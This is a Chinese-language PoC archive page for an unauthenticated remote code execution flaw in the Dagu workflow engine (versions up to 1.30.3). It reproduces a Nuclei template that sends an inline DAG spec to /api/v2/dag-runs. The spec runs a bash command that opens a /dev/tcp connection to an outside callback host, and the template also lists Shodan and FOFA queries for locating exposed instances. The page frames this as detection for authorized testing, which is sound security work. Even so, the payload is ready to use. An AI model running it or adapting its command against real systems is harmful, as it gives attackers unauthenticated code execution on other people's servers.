---
title: 'dagu-rce: Dagu Workflow Engine - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: dagu-org
product: Dagu Workflow Engine
published: '2026-03-05'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/dagu-rce.yaml
biupoc_url: https://poc.biu.life/ti/wxTWO8lmrSDsIEs4uBXX9bdBh1M3nkSMCq86mhE_PcyujuIqmTjYUmV-mcGMrrVcMSIQqUrnNFO4i1jDF1GgV_xyTAkxjZdCw6O22w
references:
- https://pentest-tools.com/vulnerabilities-exploits/dagu-workflow-engine-remote-code-execution_28998
- https://www.sentinelone.com/vulnerability-database/cve-2026-27598/
- https://synscan.net/vuln/dagu-affected-by-unauthenticated-rce-via-inline-dag-spec-in-default-configuration
- https://github.com/advisories/GHSA-6qr9-g2xw-cw92
- https://s4e.io/tools/dagu-workflow-engine-rce-scanner
- https://www.thehackerwire.com/vendor/dagu/
- https://vulnerabletarget.com/vt-dagu
- https://socdefenders.ai/cves/CVE-2026-27598
- https://github.com/dagu-org/dagu
- https://dev.to/cverports/ghsa-6qr9-g2xw-cw92-dagu-the-friendly-ghost-that-runs-your-malware-ghsa-6qr9-g2xw-cw92-4k13
---

# dagu-rce: Dagu Workflow Engine - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wxTWO8lmrSDsIEs4uBXX9bdBh1M3nkSMCq86mhE_PcyujuIqmTjYUmV-mcGMrrVcMSIQqUrnNFO4i1jDF1GgV_xyTAkxjZdCw6O22w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dagu Workflow Engine
- **收录日期**：2026-03-05
- **PoC 状态**：Public

## 描述

Dagu (<= 1.30.3) ships with authentication disabled by default. The POST /api/v2/dag-runs endpoint accepts inline YAML DAG specifications and immediately executes shell commands without credentials.

## PoC

```yaml
id: dagu-rce

info:
  name: Dagu Workflow Engine - Remote Code Execution
  author: omarkurt
  severity: critical
  description: |
    Dagu (<= 1.30.3) ships with authentication disabled by default. The POST /api/v2/dag-runs endpoint accepts inline YAML DAG specifications and immediately executes shell commands without credentials.
  remediation: Upgrade to a patched version.
  reference:
    - https://github.com/dagu-org/dagu
    - https://vulnerabletarget.com/vt-dagu
    - https://github.com/advisories/GHSA-6qr9-g2xw-cw92
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cwe-id: CWE-306
  metadata:
    verified: true
    max-request: 1
    vendor: dagu-org
    product: dagu
    shodan-query: 'title:"Dagu"'
    fofa-query: 'title="Dagu"'
  tags: dagu,rce,oob,unauth,vuln

variables:
  dag_name: "{{rand_text_alphanumeric(8)}}"

http:
  - raw:
      - |
        POST /api/v2/dag-runs HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"name":"vt-{{dag_name}}","spec":"steps:\n  - name: oob\n    command: bash -c 'echo vt > /dev/tcp/{{interactsh-url}}/80'\n"}

    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "dagRunId")'
          - 'contains(content_type, "application/json")'
          - 'contains(interactsh_protocol, "http") || contains(interactsh_protocol, "dns")'
          - 'status_code == 200'
        condition: and
# digest: 490a004630440220059e3867117ce2142c24bf39408bc63fb401a85e62476346ab672b90c84a98400220093b9cc0ccf98fad4211f3a6adeb77262e7af36bda2d14daadc8d9e68f8862ed:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_dagu-rce-dagu-workflow-engine-remote-code-execution.yaml`](../../pocs/2026/2026_dagu-rce-dagu-workflow-engine-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/dagu-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/dagu-workflow-engine-remote-code-execution_28998
- https://www.sentinelone.com/vulnerability-database/cve-2026-27598/
- https://synscan.net/vuln/dagu-affected-by-unauthenticated-rce-via-inline-dag-spec-in-default-configuration
- https://github.com/advisories/GHSA-6qr9-g2xw-cw92
- https://s4e.io/tools/dagu-workflow-engine-rce-scanner
- https://www.thehackerwire.com/vendor/dagu/
- https://vulnerabletarget.com/vt-dagu
- https://socdefenders.ai/cves/CVE-2026-27598
- https://github.com/dagu-org/dagu
- https://dev.to/cverports/ghsa-6qr9-g2xw-cw92-dagu-the-friendly-ghost-that-runs-your-malware-ghsa-6qr9-g2xw-cw92-4k13
